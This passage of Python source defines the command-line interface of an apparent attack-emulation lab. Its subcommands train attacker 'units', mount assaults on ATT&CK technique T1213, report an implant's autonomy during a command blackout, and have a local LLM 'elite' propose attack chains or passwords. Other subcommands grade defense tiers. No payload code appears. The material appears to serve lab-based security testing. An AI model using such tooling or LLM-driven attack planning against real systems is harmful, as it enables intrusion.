    tr = sub.add_parser("train", help="train a unit on the playbook; its competency grows")
    tr.add_argument("--unit", default="recrue", help="the unit to train")
    tr.add_argument("--rounds", type=int, default=1, help="training rounds")
    tr.set_defaults(func=cmd_train)

    au = sub.add_parser("assault", help="mount an assault; escalate the hard methods to the elite")
    au.add_argument("--objective", default="T1213", help="the method the assault aims to reach")
    au.set_defaults(func=cmd_assault)

    fuse_p = sub.add_parser(
        "fuse", help="the fusion payoff: a confirmed flow raises partial fragments (ARM-95)"
    )
    fuse_p.add_argument(
        "--journal", default=str(REAL_RUNTIME / "journal" / "implant.jsonl"), help="implant journal"
    )
    fuse_p.add_argument(
        "--events", default=str(REAL_RUNTIME / "events"), help="the patrols' flow events directory"
    )
    fuse_p.add_argument("--host", default="ws2", help="the machine the implant sits on")
    fuse_p.set_defaults(func=cmd_fuse)

    corr = sub.add_parser(
        "correlate", help="join two patrols' halves of an in-lab flow into one exchange (ARM-94)"
    )
    corr.add_argument(
        "--events",
        default=str(REAL_RUNTIME / "events"),
        help="the events directory the patrols' flows were read into (ARM-94)",
    )
    corr.set_defaults(func=cmd_correlate)

    fu = sub.add_parser(
        "fusion", help="report hq's reconstituted picture: fragments confirmed vs partial (ARM-93)"
    )
    fu.add_argument(
        "--journal",
        default=str(REAL_RUNTIME / "journal" / "implant.jsonl"),
        help="the implant journal to read (ARM-93)",
    )
    fu.set_defaults(func=cmd_fusion)

    cap = sub.add_parser(
        "capacity", help="report how much the implant carried out across a command blackout"
    )
    cap.add_argument(
        "--journal",
        default=str(REAL_RUNTIME / "journal" / "implant.jsonl"),
        help="the implant journal to read (ARM-92)",
    )
    cap.add_argument("--budget", type=float, default=50.0, help="records carried for a 0.5 grade")
    cap.set_defaults(func=cmd_capacity)

    at = sub.add_parser("autonomy", help="report the implant's autonomy under a command blackout")
    at.add_argument(
        "--journal",
        default=str(REAL_RUNTIME / "journal" / "implant.jsonl"),
        help="the implant journal to read (ARM-91)",
    )
    at.set_defaults(func=cmd_autonomy)

    cm = sub.add_parser("campaign", help="close the loop: a unit discovers and trains its gaps")
    cm.add_argument("--objective", default="T1213", help="the objective the unit aims to cover")
    cm.add_argument("--unit", default="soldat", help="the unit that trains up")
    cm.add_argument("--elite", action="store_true", help="source the chain from the elite (LLM)")
    cm.add_argument("--model", default="qwen2.5:0.5b", help="local Ollama model for --elite")
    cm.add_argument("--fake", action="store_true", help="offline: canned elite chain, no model")
    cm.set_defaults(func=cmd_campaign)

    cd = sub.add_parser("console-data", help="write the console's competency snapshot JSON")
    cd.set_defaults(func=cmd_console_data)

    cp = sub.add_parser("capabilities", help="the capability registry; check every one trains")
    cp.set_defaults(func=cmd_capabilities)

    df = sub.add_parser("defense-catalogue", help="render the defender's methods; check it sound")
    df.set_defaults(func=cmd_defense_catalogue)

    dg = sub.add_parser("defender-grades", help="grade each defense tier on its eligible measures")
    dg.set_defaults(func=cmd_defender_grades)

    li = sub.add_parser(
        "liaisons", help="render the liaisons into the treasure (bridges the pivot rides)"
    )
    li.set_defaults(func=cmd_liaisons)

    el = sub.add_parser("elite", help="proposer (c): the elite LLM proposes; the gate decides")
    el.add_argument("--model", default="qwen2.5:0.5b", help="local Ollama model")
    el.add_argument("--fake", action="store_true", help="offline: use a canned proposal, no model")
    el.add_argument("--plan", action="store_true", help="propose the attack chain, not a password")
    el.set_defaults(func=cmd_elite)

    ep = sub.add_parser("episode", help="capture each scenario once, whole, for the console")
    ep.add_argument(
        "--defense",
        choices=["none", "reference", "guard", "vanguard", "sentinel"],
        default="reference",
    )
    ep.add_argument(
        "--terrain",
        choices=["synthetic", "real"],
        default="synthetic",
        help="synthetic lab or the real-services terrain (ADR-009); real captures a real attack",
    )
    ep.add_argument("--scenario", action="append", help="only this scenario (repeatable)")
    ep.add_argument("--seed", type=int, help="seed (random by default)")
    ep.add_argument("--settle", type=float, default=2.0, help="seconds to wait after the attack")
    ep.add_argument("--engine", choices=sorted(ENGINES), default="docker")
    ep.add_argument("--keep-lab", action="store_true", help="leave the lab running")
    ep.set_defaults(func=cmd_episode)

    em = sub.add_parser("emit", help="stream a captured episode to hq as a live run (ADR-025)")
    em.add_argument("episode", help="path to an episodes/*.json file")
    em.add_argument("--hq", default="http://localhost:8081", help="hq base URL")
    em.add_argument("--speed", type=float, default=1.0, help="playback speed (1.0 = real time)")
    em.set_defaults(func=cmd_emit)

    ge = sub.add_parser("general", help="the terminal général: objective, strategy, approvals")
    add_general_arguments(ge)
    ge.set_defaults(func=cmd_general)
    return parser


def main(argv=None):
    args = build_parser().parse_args(argv)
    return args.func(args)


def build_shu_parser():
    """The `shu` command (ARM-107): the terminal général alone, with the options of
    `bench general`."""
    parser = argparse.ArgumentParser(
        prog="shu",
        description="The terminal général: state an objective, approve or reject the orders.",
        epilog="The bench's other commands: python -m bench --help",
    )
    add_general_arguments(parser)
    return parser


def shu(argv=None):
    """Entry point of the `shu` console script: the same général as `python -m bench general`."""
    return cmd_general(build_shu_parser().parse_args(argv))


if __name__ == "__main__":
    sys.exit(main())
